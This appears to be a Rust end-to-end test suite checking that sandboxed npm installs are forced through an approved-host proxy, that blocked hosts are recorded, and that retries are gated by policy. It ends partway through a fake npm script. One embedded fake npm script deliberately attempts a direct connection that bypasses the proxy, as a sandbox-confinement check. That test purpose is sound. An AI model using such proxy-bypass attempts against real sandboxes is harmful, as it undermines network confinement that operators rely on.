//! End-to-end test of `crates/tamma-git/src/setup.rs` dependency-install wiring running a real
//! fake `npm` package manager inside the real OS sandbox (`macOS Seatbelt` / `Linux bwrap`).
//!
//! Verifies:
//! 1. Approved fake registry works through Tamma's per-install proxy using the proxy env vars
//!    injected by `setup.rs` (including one-time credential).
//! 2. Attempting to bypass the proxy and connect directly to a real reachable TCP listener fails
//!    inside the OS sandbox (proving `setup.rs` never enables `outbound_internet`).
//! 3. An unapproved host gets `403`, fails the install, and is recorded in
//!    `DepsRecord.blocked_hosts`.
//! 4. An optional-package host blocked during an install that still exits 0 is preserved on
//!    `DepsRecord.blocked_hosts` as a quiet notice while `DepsOutcome::Ready` is returned.
//! 5. Answering `GATE_BLOCKED` covers ONE retry; if the install is blocked again by the same
//!    host set, `before_step_deps_check` returns `DepsGate::Failed` naming "still blocked" with
//!    no endless retry loop.
#![allow(clippy::disallowed_types)]
#![cfg(unix)]
#![allow(clippy::unwrap_used, clippy::expect_used)]

mod common;

use std::io::{BufRead, BufReader, Write};
use std::net::{IpAddr, Ipv4Addr, TcpListener};
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::Arc;

use serde_json::json;
use tamma_core::agent_pids::AgentPidRegistry;
use tamma_core::spawn_retry::write_executable;
use tamma_git::install_proxy::{AllowedInstallHost, BlockedReason};
use tamma_git::{
    CheckoutMode, CreateRequest, DepsHooks, DepsInstallRun, DepsOutcome, DepsRetryPrepare,
    DepsRetryResult, Git, SetupPlan, Workspace, WorkspaceConfig,
};
use tamma_sandbox::{Sandbox, SandboxConfig};
use tamma_workflows::deps::{DepsGate, StepClass, GATE_BLOCKED};
use tamma_workflows::engine::WorkflowRow;
use tamma_workflows::{Workflows, WorkflowsConfig};

const CHILD_ROOT_ENV: &str = "TAMMA_TEST_INSTALL_PROXY_E2E_ROOT";

#[cfg(target_os = "linux")]
fn linux_full_required() -> bool {
    std::env::var("TAMMA_SANDBOX_REQUIRE")
        .ok()
        .is_some_and(|v| v.split(',').any(|p| p.trim().eq_ignore_ascii_case("full")))
}

fn non_loopback_listener() -> Option<(TcpListener, IpAddr, u16)> {
    let probe = std::net::UdpSocket::bind((Ipv4Addr::UNSPECIFIED, 0)).ok()?;
    probe.connect("198.51.100.1:443").ok()?;
    let ip = probe.local_addr().ok()?.ip();
    if ip.is_loopback() || ip.is_unspecified() {
        return None;
    }
    let listener = TcpListener::bind((ip, 0)).ok()?;
    let port = listener.local_addr().ok()?.port();
    Some((listener, ip, port))
}

#[test]
fn setup_rs_sandboxed_install_uses_proxy_blocks_bypass_keeps_optional_and_stops_retry_loop() {
    if let Some(root) = std::env::var_os(CHILD_ROOT_ENV) {
        run_e2e(Path::new(&root));
        return;
    }

    // Put our fake `npm` and `node` in a neutral, non-world-writable directory so
    // `resolve_trusted_binary` accepts them without polluting other tests' PATH.
    let neutral = tamma_core::tool_path::neutral_temp_root()
        .expect("neutral temp root outside ~/.tamma or app dirs");
    let tmp = tempfile::Builder::new()
        .prefix("tpe2e")
        .tempdir_in(neutral)
        .unwrap();
    let root = tmp.path().canonicalize().unwrap();
    let bin = root.join("tools");
    std::fs::create_dir(&bin).unwrap();
    std::fs::set_permissions(&bin, std::fs::Permissions::from_mode(0o755)).unwrap();

    write_executable(&bin.join("node"), "#!/bin/sh\nprintf 'v22.3.0\\n'\n").unwrap();
    write_executable(&bin.join("npm"), FAKE_NPM_SCRIPT).unwrap();

    let base_path = std::env::var_os("PATH").unwrap_or_default();
    let mut path_entries = vec![bin.clone()];
    path_entries.extend(std::env::split_paths(&base_path));
    let child_path = std::env::join_paths(path_entries).unwrap();

    let output = Command::new(std::env::current_exe().unwrap())
        .args([
            "--exact",
            "setup_rs_sandboxed_install_uses_proxy_blocks_bypass_keeps_optional_and_stops_retry_loop",
            "--nocapture",
        ])
        .env(CHILD_ROOT_ENV, &root)
        .env("PATH", child_path)
        .output()
        .unwrap();

    assert!(
        output.status.success(),
        "e2e child failed:\nstdout:\n{}\nstderr:\n{}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr),
    );
}

const FAKE_NPM_SCRIPT: &str = r#"#!/usr/bin/env python3
import base64, os, socket, sys, urllib.parse

mode = open("mode.txt").read().strip()
proxy_url = os.environ.get("HTTPS_PROXY") or os.environ.get("HTTP_PROXY") or ""
if not proxy_url:
    sys.stderr.write("missing proxy env\n")
    sys.exit(2)

parsed = urllib.parse.urlparse(proxy_url)
proxy_host = parsed.hostname
proxy_port = parsed.port
user = urllib.parse.unquote(parsed.username or "")
pw = urllib.parse.unquote(parsed.password or "")
auth = base64.b64encode(f"{user}:{pw}".encode()).decode()

def proxy_get(host, port, path="/pkg"):
    with socket.create_connection((proxy_host, proxy_port), timeout=5) as s:
        req = (
            f"GET http://{host}:{port}{path} HTTP/1.1\r\n"
            f"Host: {host}:{port}\r\n"
            f"Proxy-Authorization: Basic {auth}\r\n"
            f"User-Agent: npm/10.9.0\r\n"
            f"Connection: close\r\n\r\n"
        )
        s.sendall(req.encode())
        chunks = []
        while True:
            data = s.recv(4096)
            if not data:
                break
            chunks.append(data)
        return b"".join(chunks).decode("utf-8", "replace")

def proxy_connect(host, port):
    with socket.create_connection((proxy_host, proxy_port), timeout=5) as s:
        req = (
            f"CONNECT {host}:{port} HTTP/1.1\r\n"
            f"Host: {host}:{port}\r\n"
            f"Proxy-Authorization: Basic {auth}\r\n"
            f"User-Agent: npm/10.9.0\r\n\r\n"
        )
        s.sendall(req.encode())
        return s.recv(4096).decode("utf-8", "replace")

if mode.startswith("ok:"):
    reg_port = int(mode.split(":", 1)[1])
    resp = proxy_get("127.0.0.1", reg_port)
    if "FAKE_PACKAGE_OK" not in resp:
        sys.stderr.write(f"expected FAKE_PACKAGE_OK, got: {resp}\n")
        sys.exit(3)
    sys.exit(0)

if mode.startswith("slow_ok:"):
    import time
    reg_port = int(mode.split(":", 1)[1])
    time.sleep(0.6)
    resp = proxy_get("127.0.0.1", reg_port)
    if "FAKE_PACKAGE_OK" not in resp:
        sys.stderr.write(f"expected FAKE_PACKAGE_OK, got: {resp}\n")
        sys.exit(3)
    sys.exit(0)

if mode.startswith("bypass_and_block:"):
    _, direct_ip, direct_port_s = mode.split(":", 2)
    direct_port = int(direct_port_s)
    # 1. Direct connection bypassing proxy MUST fail inside the OS sandbox!
    try:
        with socket.create_connection((direct_ip, direct_port), timeout=2):
            sys.stderr.write("SECURITY FAILURE: direct connection succeeded inside sandbox!\n")
            sys.exit(99)
    except OSError:
        pass
    # 2. Request an unapproved site through the proxy -> must receive 403 and exit non-zero.
    resp = proxy_connect("blocked-e2e.example", 443)
    if not resp.startswith("HTTP/1.1 403"):
        sys.stderr.write(f"expected 403 from proxy, got: {resp}\n")
        sys.exit(4)
    sys.exit(7)

if mode.startswith("optional_block:"):
    reg_port = int(mode.split(":", 1)[1])
    ok_resp = proxy_get("127.0.0.1", reg_port)
    if "FAKE_PACKAGE_OK" not in ok_resp:
        sys.stderr.write(f"expected FAKE_PACKAGE_OK, got: {ok_resp}\n")
        sys.exit(5)
    # Optional package triggers a 403, but npm still exits 0.
    opt_resp = proxy_connect("optional-e2e.example", 443)
    if not opt_resp.startswith("HTTP/1.1 403"):
        sys.stderr.write(f"expected 403 for optional host, got: {opt_resp}\n")
        sys.exit(6)
    sys.exit(0)

if mode == "still_blocked":
    resp = proxy_connect("still-blocked.example", 443)
    if not resp.startswith("HTTP/1.1 403"):
        sys.stderr.write(f"expected 403, got: {resp}\n")
        sys.exit(8)
    sys.exit(9)

sys.stderr.write(f"unknown mode: {mode}\n")
sys.exit(10)
"#;

fn make_git_repo(git: &Git, dir: &Path, mode: &str) {
    std::fs::create_dir_all(dir).unwrap();
    for args in [
        &["init", "--template=", "-b", "main"][..],
        &["config", "user.name", "Fixture"],
        &["config", "user.email", "fixture@example.invalid"],
        &["config", "commit.gpgsign", "false"],
    ] {
        git.cmd(dir).args(args).run().unwrap();
    }
    std::fs::write(dir.join("package.json"), r#"{"name":"e2e-app"}"#).unwrap();
    std::fs::write(
        dir.join("package-lock.json"),
        r#"{"lockfileVersion":3,"packages":{"":{}}}"#,
    )
    .unwrap();
    std::fs::write(dir.join("mode.txt"), mode).unwrap();
    git.cmd(dir).args(["add", "-A"]).run().unwrap();
    git.cmd(dir)
        .args(["commit", "-m", "fixture"])
        .run()
        .unwrap();
}

fn spawn_fake_registry(requests: usize) -> (u16, std::thread::JoinHandle<()>) {
    let listener = TcpListener::bind((Ipv4Addr::LOCALHOST, 0)).unwrap();
    let port = listener.local_addr().unwrap().port();
    let handle = std::thread::spawn(move || {
        for _ in 0..requests {
            let Ok((mut s, _)) = listener.accept() else {
                break;
            };
            let mut reader = BufReader::new(s.try_clone().unwrap());
            loop {
                let mut line = String::new();
                if reader.read_line(&mut line).unwrap_or(0) == 0 || line == "\r\n" || line == "\n" {
                    break;
                }
            }
            let _ = s.write_all(
                b"HTTP/1.1 200 OK\r\nContent-Length: 15\r\nConnection: close\r\n\r\nFAKE_PACKAGE_OK",
            );
        }
    });
    (port, handle)
}

fn run_e2e(root: &Path) {
    let home = root.join("h");
    let state = home.join(".tamma");
    std::fs::create_dir_all(&state).unwrap();
    std::fs::set_permissions(&state, std::fs::Permissions::from_mode(0o700)).unwrap();
    let probe_bin = PathBuf::from(env!("CARGO_BIN_EXE_tammad"));
    let sb = match Sandbox::start(&SandboxConfig {
        probe: probe_bin,
        state_root: state.clone(),
        home: home.clone(),
    }) {
        Ok(sb) => sb,
        Err(err) => {
            #[cfg(target_os = "linux")]
            if linux_full_required() {
                panic!(
                    "TAMMA_SANDBOX_REQUIRE includes 'full' on Linux, so install sandbox MUST start; got {err:?}"
                );
            }
            eprintln!("skipping install_proxy_e2e: sandbox unavailable ({err:?})");
            return;
        }
    };
    if !sb.supports_deps_install() {
        #[cfg(target_os = "linux")]
        if linux_full_required() {
            panic!(
                "TAMMA_SANDBOX_REQUIRE includes 'full' on Linux, so install sandbox MUST support deps install; kind={:?}",
                sb.kind()
            );
        }
        eprintln!(
            "skipping install_proxy_e2e: sandbox kind {:?} does not support deps install proxy",
            sb.kind()
        );
        return;
    }

    let sb = Arc::new(sb);
    let git = Git::system().unwrap();
    let (reg_port, reg_handle) = spawn_fake_registry(2);

    // Real reachable listener (prefer non-loopback LAN IP, fallback to loopback if offline host).
    let (direct_listener, direct_ip, direct_port) = non_loopback_listener().unwrap_or_else(|| {
        let l = TcpListener::bind((Ipv4Addr::LOCALHOST, 0)).unwrap();
        let p = l.local_addr().unwrap().port();
        (l, IpAddr::V4(Ipv4Addr::LOCALHOST), p)
    });
    // Confirm the listener really IS reachable unconfined before testing confinement!
    std::net::TcpStream::connect_timeout(
        &std::net::SocketAddr::new(direct_ip, direct_port),
        std::time::Duration::from_secs(2),
    )
    .expect("direct listener must be reachable unconfined");

    let ws = Arc::new(Workspace::open(WorkspaceConfig::new(state.join("worktrees"))).unwrap());
    ws.set_setup_hooks(Arc::new(|_| SetupPlan::NoScript), Arc::new(|_, _| {}));
    ws.set_deps_hooks(DepsHooks {
        policy_allows: Some(Arc::new(|_| false)),
        install_sandbox: Some(Arc::clone(&sb)),
        ..DepsHooks::default()
    });
    ws.set_install_hosts_provider(Some(Arc::new(move |_wt, _wf, _root| {
        vec![AllowedInstallHost {
            host: "127.0.0.1".into(),
            port: Some(reg_port),
            user_added: true,
            allow_private: true,
        }]
    })));

    // 1. Approved fake registry works through proxy.
    let repo_ok = root.join("repo-ok");
    make_git_repo(&git, &repo_ok, &format!("ok:{reg_port}"));
    let wt_ok = ws
        .create(&CreateRequest {
            repo_path: repo_ok,
            workflow_id: "wf-ok".into(),
            base_ref: "main".into(),
            mode: CheckoutMode::Branch,
            start_from_origin: false,
        })
        .unwrap();
    let DepsInstallRun::Completed(done_ok) = ws
        .run_deps_install_for_plan(&wt_ok.worktree_id, None)
        .unwrap()
    else {
        panic!("expected Completed for approved registry install");
    };
    assert_eq!(done_ok.outcome, DepsOutcome::Ready);
    assert!(done_ok.blocked_hosts.is_empty());

    // 2. Direct bypass fails inside the OS sandbox AND unapproved host is recorded.
    let repo_blk = root.join("repo-blk");
    make_git_repo(
        &git,
        &repo_blk,
        &format!("bypass_and_block:{direct_ip}:{direct_port}"),
    );
    let wt_blk = ws
        .create(&CreateRequest {
            repo_path: repo_blk,
            workflow_id: "wf-blk".into(),
            base_ref: "main".into(),
            mode: CheckoutMode::Branch,
            start_from_origin: false,
        })
        .unwrap();
    let DepsInstallRun::Completed(done_blk) = ws
        .run_deps_install_for_plan(&wt_blk.worktree_id, None)
        .unwrap()
    else {
        panic!("expected Completed for blocked install");
    };
    assert_eq!(done_blk.outcome, DepsOutcome::Failed);
    assert_eq!(done_blk.blocked_hosts.len(), 1);
    assert_eq!(done_blk.blocked_hosts[0].host, "blocked-e2e.example");
    assert_eq!(done_blk.blocked_hosts[0].port, 443);
    assert_eq!(
        done_blk.blocked_hosts[0].reason,
        BlockedReason::HostNotAllowed
    );

    // 3. Optional-package block on exit 0 keeps blocked_hosts while returning Ready.
    let repo_opt = root.join("repo-opt");
    make_git_repo(&git, &repo_opt, &format!("optional_block:{reg_port}"));
    let wt_opt = ws
        .create(&CreateRequest {
            repo_path: repo_opt,
            workflow_id: "wf-opt".into(),
            base_ref: "main".into(),
            mode: CheckoutMode::Branch,
            start_from_origin: false,
        })
        .unwrap();
    let DepsInstallRun::Completed(done_opt) = ws
        .run_deps_install_for_plan(&wt_opt.worktree_id, None)
        .unwrap()
    else {
        panic!("expected Completed for optional-block install");
    };
    assert_eq!(done_opt.outcome, DepsOutcome::Ready);
    assert_eq!(done_opt.blocked_hosts.len(), 1);
    assert_eq!(done_opt.blocked_hosts[0].host, "optional-e2e.example");

    // 4. Blocking #1 end-to-end: one answer covers ONE retry; if still blocked by the same set,
    //    `before_step_deps_check` returns `DepsGate::Failed("... still blocked ...")`, no loop!
    let repo_loop = root.join("repo-loop");
    make_git_repo(&git, &repo_loop, "still_blocked");
    let wt_loop = ws
        .create(&CreateRequest {
            repo_path: repo_loop.clone(),
            workflow_id: "wf-loop".into(),
            base_ref: "main".into(),
            mode: CheckoutMode::Branch,
            start_from_origin: false,
        })
        .unwrap();

    // Intentionally do NOT wire `wf.install_hosts_for_project` into `ws` here so the retry stays
    // blocked by the exact same host `still-blocked.example:443`.
    let DepsInstallRun::Completed(first_fail) = ws
        .run_deps_install_for_plan(&wt_loop.worktree_id, None)
        .unwrap()
    else {
        panic!("expected Completed for first fail");
    };
    assert_eq!(first_fail.outcome, DepsOutcome::Failed);
    assert_eq!(first_fail.blocked_hosts.len(), 1);
    assert_eq!(first_fail.blocked_hosts[0].host, "still-blocked.example");

    ws.mark_deps_awaiting_blocked_host_approval(
        &wt_loop.worktree_id,
        first_fail.blocked_hosts.clone(),
        false,
    )
    .unwrap();

    let mut wf_cfg = WorkflowsConfig::new(state.join("workflows"), AgentPidRegistry::new());
    wf_cfg.ports.workspace = Some(Arc::clone(&ws));
    let wf = Workflows::open(wf_cfg, tamma_workflows::events::null_sink()).unwrap();
    let started = wf
        .workflow_start(
            json!({
                "definition_id": "adl.plan",
                "issue_id": "ISS-LOOP",
                "project_id": "proj-loop",
                "repo_path": repo_loop.to_string_lossy(),
                "dry_run": true,
            }),
            "local-uid:1",
        )
        .unwrap();
    let row = WorkflowRow {
        workflow_id: started["workflow_id"].as_str().unwrap().to_owned(),
        definition_id: "adl.plan".into(),
        definition_version: 1,
        issue_id: "ISS-LOOP".into(),
        project_id: "proj-loop".into(),
        correlation_id: "corr-loop".into(),
        status: "running".into(),
        generation: 0,
        stage_index: 0,
        dry_run: false,
        params: json!({"repo_path": repo_loop}),
        graph: Vec::new(),
        accepted: Default::default(),
        outputs: Default::default(),
        escalation: None,
        occurrence_id: None,
        created_at: String::new(),
        updated_at: String::new(),
    };

    let DepsGate::Wait { task_id, .. } = wf
        .before_step_deps_check(&row, &wt_loop.worktree_id, StepClass::TestOrRun)
        .unwrap()
    else {
        panic!("expected Wait on GATE_BLOCKED");
    };
    let inbox = wf.task_inbox_local(json!({"state": "pending"})).unwrap();
    let task = inbox["tasks"]
        .as_array()
        .unwrap()
        .iter()
        .find(|t| t["task_id"] == task_id)
        .unwrap();
    assert_eq!(task["subject"]["kind"], GATE_BLOCKED);

    // Accept the blocked-host card once.
    wf.task_respond_from(
        json!({
            "task_id": task_id,
            "expected_revision": 1,
            "command_id": "cmd-allow-still-blocked",
            "response": "accept",
            "allow_install_hosts": [{"host": "still-blocked.example", "port": 443}],
        }),
        "local-uid:1",
        true,
    )
    .unwrap();

    // Resuming runs ONE retry, hits the exact same blocked host set, and MUST fail clearly
    // ("still blocked") with NO endless loop!
    let after = wf
        .before_step_deps_check(&row, &wt_loop.worktree_id, StepClass::TestOrRun)
        .unwrap();
    match after {
        DepsGate::Failed(msg) => {
            assert!(
                msg.contains("still blocked") && msg.contains("still-blocked.example"),
                "expected clear still-blocked error, got: {msg}"
            );
        }
        other => panic!("expected DepsGate::Failed(still blocked), got {other:?}"),
    }

    drop(direct_listener);
    let _ = reg_handle.join();

    // 5. Standalone thread worktree retry flow:
    //    - Refuses gone worktree (`NotFound`)
    //    - Refuses when policy does not auto-allow (`PolicyRequired`, e.g. dial too low or scripts)
    //    - Concurrent double press starts ONE install and refuses the second (`Conflict`)
    //    - Full end-to-end: blocked on initial provision -> allowed via `governance_install_hosts_add`
    //      -> retried via `retry_deps_install` -> Ready (and retry again once Ready is refused).
    run_standalone_retry_e2e(root, &git, &state, Arc::clone(&sb));
}

fn run_standalone_retry_e2e(root: &Path, git: &Git, state: &Path, sb_arc: Arc<Sandbox>) {
    let (reg_port, reg_handle) = spawn_fake_registry(1);

    let ws_dir = state.join("worktrees-retry");
    let ws = Arc::new(Workspace::open(WorkspaceConfig::new(ws_dir)).unwrap());
    let wf_cfg = WorkflowsConfig::new(state.join("workflows-retry"), AgentPidRegistry::new());
    let wf = Arc::new(Workflows::open(wf_cfg, tamma_workflows::events::null_sink()).unwrap());

    // Dial starts at 50 (allows `deps.install.locked`, NEVER `deps.install.scripts` at 85).
    let allow_locked = Arc::new(std::sync::atomic::AtomicBool::new(true));
    let allow_locked_flag = Arc::clone(&allow_locked);
    ws.set_setup_hooks(Arc::new(|_| SetupPlan::NoScript), Arc::new(|_, _| {}));
    ws.set_deps_hooks(DepsHooks {
        policy_allows: Some(Arc::new(move |action_id| {
            action_id == "deps.install.locked"
                && allow_locked_flag.load(std::sync::atomic::Ordering::SeqCst)
        })),
        install_sandbox: Some(Arc::clone(&sb_arc)),
        ..DepsHooks::default()
    });
    let wf_for_hosts = Arc::clone(&wf);
    ws.set_install_hosts_provider(Some(Arc::new(move |_wt, _wf, _root| {
        wf_for_hosts.install_hosts_for_project(Some("proj-thread-retry"))
    })));

    // 5a. Gone worktree is refused (`NotFound`).
    assert!(
        matches!(
            ws.retry_deps_install("wt-does-not-exist"),
            Err(tamma_git::GitError::NotFound(_))
        ),
        "missing worktree must return NotFound"
    );

    // 5b. Repo with a package install script (`deps.install.scripts`, level 85) MUST be refused by
    //     policy when only `deps.install.locked` (level 50) is auto-allowed — never skips script gate.
    let script_repo = root.join("repo-retry-scripts");
    make_git_repo(git, &script_repo, &format!("ok:{reg_port}"));
    std::fs::write(
        script_repo.join("package-lock.json"),
        r#"{"lockfileVersion":3,"packages":{"":{},"node_modules/native-pkg":{"version":"1.0.0","hasInstallScript":true}}}"#,
    )
    .unwrap();
    git.cmd(&script_repo).args(["add", "-A"]).run().unwrap();
    git.cmd(&script_repo)
        .args(["commit", "-m", "add install script package"])
        .run()
        .unwrap();
    let wt_scripts = ws
        .create(&CreateRequest {
            repo_path: script_repo,
            workflow_id: "thr-scripts".into(),
            base_ref: "main".into(),
            mode: CheckoutMode::Branch,
            start_from_origin: false,
        })
        .unwrap();
    assert_eq!(
        ws.retry_deps_install(&wt_scripts.worktree_id).unwrap(),
        DepsRetryResult::PolicyRequired {
            action_id: "deps.install.scripts".into(),
        },
        "retry must not bypass script approval policy"
    );

    // 5c. Standalone thread worktree: initial provision fails because 127.0.0.1:<reg_port> is not
    //     yet on the approved hosts list.
    let repo = root.join("repo-thread-retry");
    make_git_repo(git, &repo, &format!("slow_ok:{reg_port}"));
    let wt = ws
        .create(&CreateRequest {
            repo_path: repo,
            workflow_id: "thr-standalone-1".into(),
            base_ref: "main".into(),
            mode: CheckoutMode::Branch,
            start_from_origin: false,
        })
        .unwrap();
    let outcome_after_first = ws
        .wait_for_pending_deps_install(&wt.worktree_id, std::time::Duration::from_secs(15))
        .unwrap();
    assert_eq!(outcome_after_first, DepsOutcome::Failed);
    let failed_deps = ws.get(&wt.worktree_id).unwrap().deps.unwrap();
    assert_eq!(failed_deps.blocked_hosts.len(), 1);
    assert_eq!(failed_deps.blocked_hosts[0].host, "127.0.0.1");
    assert_eq!(failed_deps.blocked_hosts[0].port, reg_port);
    assert_eq!(
        failed_deps.blocked_hosts[0].reason,
        BlockedReason::HostNotAllowed
    );

    // 5d. With dial lowered (`policy_allows` false), retry is refused with `PolicyRequired` AND
    //     releases its reservation so the next retry never gets `AlreadyRunning`.
    allow_locked.store(false, std::sync::atomic::Ordering::SeqCst);
    assert_eq!(
        ws.retry_deps_install(&wt.worktree_id).unwrap(),
        DepsRetryResult::PolicyRequired {
            action_id: "deps.install.locked".into(),
        },
        "retry must respect lowered automation dial"
    );
    assert!(
        !ws.is_deps_install_running(&wt.worktree_id),
        "refused retry must release starting_deps_installs reservation"
    );
    allow_locked.store(true, std::sync::atomic::Ordering::SeqCst);

    // 5e. Allow the blocked site via the existing `governance_install_hosts_add` (project scope).
    wf.governance_install_hosts_add(
        json!({
            "host": "127.0.0.1",
            "port": reg_port,
            "project_id": "proj-thread-retry",
            "allow_private": true,
        }),
        "local-uid:1",
    )
    .unwrap();

    // 5f. Double-press: two concurrent `retry_deps_install` calls start EXACTLY ONE install, and
    //     the second returns `AlreadyRunning`.
    let barrier = Arc::new(std::sync::Barrier::new(2));
    let ws_a = Arc::clone(&ws);
    let ws_b = Arc::clone(&ws);
    let id_a = wt.worktree_id.clone();
    let id_b = wt.worktree_id.clone();
    let bar_a = Arc::clone(&barrier);
    let bar_b = Arc::clone(&barrier);
    let t_a = std::thread::spawn(move || {
        bar_a.wait();
        ws_a.retry_deps_install(&id_a)
    });
    let t_b = std::thread::spawn(move || {
        bar_b.wait();
        ws_b.retry_deps_install(&id_b)
    });
    let res_a = t_a.join().unwrap();
    let res_b = t_b.join().unwrap();
    let started_count = [&res_a, &res_b]
        .iter()
        .filter(|r| matches!(r, Ok(DepsRetryResult::Started(_))))
        .count();
    let already_running_count = [&res_a, &res_b]
        .iter()
        .filter(|r| matches!(r, Ok(DepsRetryResult::AlreadyRunning)))
        .count();
    assert_eq!(
        started_count, 1,
        "double press must start exactly one retry: a={res_a:?} b={res_b:?}"
    );
    assert_eq!(
        already_running_count, 1,
        "second press must be refused as already running: a={res_a:?} b={res_b:?}"
    );

    // 5g. Item 1b: a workflow's `run_deps_install_for_plan` arriving while the retry is in progress
    //     MUST wait for the in-flight install instead of spawning a second one or failing, and
    //     returns `Completed(Ready)` cleanly once it finishes!
    let run_while_retrying = ws
        .run_deps_install_for_plan(&wt.worktree_id, None)
        .expect("run_deps_install_for_plan waiting on in-flight retry must not fail");
    let DepsInstallRun::Completed(ready_from_wait) = run_while_retrying else {
        panic!("expected Completed after waiting on in-flight retry");
    };
    assert_eq!(ready_from_wait.outcome, DepsOutcome::Ready);
    assert!(ready_from_wait.blocked_hosts.is_empty());

    // 5h. Retrying once dependencies are already Ready is refused (`AlreadyReady`).
    assert_eq!(
        ws.retry_deps_install(&wt.worktree_id).unwrap(),
        DepsRetryResult::AlreadyReady,
        "retrying an already-ready worktree must return AlreadyReady"
    );

    // 5i. Small Item 2: if policy or sandbox changes between `prepare_deps_retry` and
    //     `start_deps_retry`, `start_deps_retry` leaves the worktree's blocked record intact
    //     (so the notice stays) and returns the matching refusal (`PolicyRequired` / `NoSandbox`).
    let blocked_fixture = vec![tamma_git::BlockedInstallHost {
        host: "changed.vendor.example".into(),
        port: 443,
        reason: BlockedReason::HostNotAllowed,
        requester: Some("npm/10.9.0".into()),
    }];
    ws.mark_deps_awaiting_blocked_host_approval(&wt.worktree_id, blocked_fixture.clone(), false)
        .unwrap();
    ws.set_deps_hooks(DepsHooks {
        policy_allows: Some(Arc::new(|_| true)),
        install_sandbox: Some(Arc::clone(&sb_arc)),
        ..DepsHooks::default()
    });
    let DepsRetryPrepare::Ready(ticket_policy) = ws.prepare_deps_retry(&wt.worktree_id).unwrap()
    else {
        panic!("expected Ready ticket before policy change");
    };
    // Lower policy between prepare and start:
    ws.set_deps_hooks(DepsHooks {
        policy_allows: Some(Arc::new(|_| false)),
        install_sandbox: Some(Arc::clone(&sb_arc)),
        ..DepsHooks::default()
    });
    assert_eq!(
        ws.start_deps_retry(*ticket_policy).unwrap(),
        DepsRetryResult::PolicyRequired {
            action_id: "deps.install.locked".into(),
        }
    );
    let after_policy_drop = ws.get(&wt.worktree_id).unwrap().deps.unwrap();
    assert_eq!(after_policy_drop.outcome, DepsOutcome::Failed);
    assert_eq!(after_policy_drop.blocked_hosts, blocked_fixture);

    // Restore policy, prepare again, then drop sandbox between prepare and start:
    ws.set_deps_hooks(DepsHooks {
        policy_allows: Some(Arc::new(|_| true)),
        install_sandbox: Some(Arc::clone(&sb_arc)),
        ..DepsHooks::default()
    });
    let DepsRetryPrepare::Ready(ticket_sb) = ws.prepare_deps_retry(&wt.worktree_id).unwrap() else {
        panic!("expected Ready ticket before sandbox change");
    };
    ws.set_deps_hooks(DepsHooks {
        policy_allows: Some(Arc::new(|_| true)),
        install_sandbox: None,
        ..DepsHooks::default()
    });
    assert_eq!(
        ws.start_deps_retry(*ticket_sb).unwrap(),
        DepsRetryResult::NoSandbox
    );
    let after_sb_drop = ws.get(&wt.worktree_id).unwrap().deps.unwrap();
    assert_eq!(after_sb_drop.outcome, DepsOutcome::Failed);
    assert_eq!(after_sb_drop.blocked_hosts, blocked_fixture);

    let _ = reg_handle.join();
}

/// Real OS sandbox regression test for Item 3 & MUST (`DepsGate::Cancelled`):
/// 1. Closing the app (`close_load_gate`) mid-way through the blocked-site retry (`deps.rs:697`)
///    stops promptly with `DAEMON_STOPPING`. After reopening (fresh `Workflows` on the same DB),
///    `before_step_deps_check` offers a fresh `GATE_BLOCKED` card (`DepsGate::Wait`) instead of
///    treating the retry as used up, and accepting the fresh card allows the retry to succeed.
/// 2. Cancelling the run mid-way through the blocked-site retry stops promptly with
///    `DepsGate::Cancelled`, recording neither `IMPLEMENT.DEPS.DECLINED` nor
///    `IMPLEMENT.DEPS.FAILED` on the workflow.
const CHILD_RETRY_STOP_ENV: &str = "TAMMA_TEST_BLOCKED_RETRY_STOP_ROOT";

#[test]
fn blocked_site_retry_reoffers_card_after_app_close_and_cancels_cleanly_on_cancel() {
    if let Some(root) = std::env::var_os(CHILD_RETRY_STOP_ENV) {
        run_blocked_site_retry_stop_e2e(Path::new(&root));
        return;
    }

    let neutral = tamma_core::tool_path::neutral_temp_root()
        .expect("neutral temp root outside ~/.tamma or app dirs");
    let tmp = tempfile::Builder::new()
        .prefix("tpretry")
        .tempdir_in(neutral)
        .unwrap();
    let root = tmp.path().canonicalize().unwrap();
    let bin = root.join("tools");
    std::fs::create_dir(&bin).unwrap();
    std::fs::set_permissions(&bin, std::fs::Permissions::from_mode(0o755)).unwrap();

    write_executable(&bin.join("node"), "#!/bin/sh\nprintf 'v22.3.0\\n'\n").unwrap();
    write_executable(&bin.join("npm"), FAKE_RETRY_STOP_NPM_SCRIPT).unwrap();

    let base_path = std::env::var_os("PATH").unwrap_or_default();
    let mut path_entries = vec![bin.clone()];
    path_entries.extend(std::env::split_paths(&base_path));
    let child_path = std::env::join_paths(path_entries).unwrap();

    let output = Command::new(std::env::current_exe().unwrap())
        .args([
            "--exact",
            "blocked_site_retry_reoffers_card_after_app_close_and_cancels_cleanly_on_cancel",
            "--nocapture",
        ])
        .env(CHILD_RETRY_STOP_ENV, &root)
        .env("PATH", child_path)
        .output()
        .unwrap();

    assert!(
        output.status.success(),
        "blocked-site retry stop e2e child failed:\nstdout:\n{}\nstderr:\n{}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr),
    );
}

const FAKE_RETRY_STOP_NPM_SCRIPT: &str = r#"#!/usr/bin/env python3
import base64, os, socket, sys, time, urllib.parse

mode_file = os.path.join(os.getcwd(), ".retry-mode")
mode = open(mode_file).read().strip() if os.path.exists(mode_file) else "block"
if mode == "sleep":
    open(os.path.join(os.getcwd(), ".retry-started"), "w").write("1")
    time.sleep(15)
    sys.exit(1)

proxy_url = os.environ.get("HTTPS_PROXY") or os.environ.get("HTTP_PROXY") or ""
parsed = urllib.parse.urlparse(proxy_url)
proxy_host = parsed.hostname
proxy_port = parsed.port
user = urllib.parse.unquote(parsed.username or "")
pw = urllib.parse.unquote(parsed.password or "")
auth = base64.b64encode(f"{user}:{pw}".encode()).decode()

target = open(os.path.join(os.getcwd(), ".retry-target")).read().strip() if mode == "allow" else "blocked-stop.example:443"
s = socket.create_connection((proxy_host, proxy_port), timeout=5)
req = (
    f"CONNECT {target} HTTP/1.1\r\n"
    f"Host: {target}\r\n"
    f"Proxy-Authorization: Basic {auth}\r\n"
    f"User-Agent: npm/10.9.0\r\n\r\n"
)
s.sendall(req.encode())
resp = s.recv(4096).decode(errors="replace")
if resp.startswith("HTTP/1.1 200"):
    s.sendall(b"GET /pkg HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n")
    body = s.recv(4096).decode(errors="replace")
    s.close()
